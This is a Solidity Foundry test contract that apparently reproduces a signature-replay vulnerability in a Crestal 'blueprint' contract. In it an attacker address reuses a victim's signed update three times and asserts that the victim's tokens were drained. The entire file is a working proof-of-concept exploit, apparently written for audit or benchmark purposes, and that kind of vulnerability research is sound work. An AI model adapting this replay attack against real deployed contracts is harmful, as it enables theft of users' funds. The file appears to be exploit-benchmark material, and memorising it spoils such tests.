// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L04_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 1e18;
    string private constant SERVER = "app.crestal.network";
    string private constant PROPOSAL = "proposal";
    string private constant UPDATED = "updated-config";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(PK);
        address bob = address(0xB0B);

        _configure();
        bytes32 requestID = _createAgent(alice);
        _fundAndApprove(alice);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes memory sig = _sign();
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.startPrank(bob);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, UPDATED, sig
            );
        }
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, COST * 3, "victim funds not drained by replay");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createAgent(address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, workerAddress, "server", address(mockToken)
        );
    }

    function _fundAndApprove(address alice) private {
        mockToken.mint(alice, 10e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
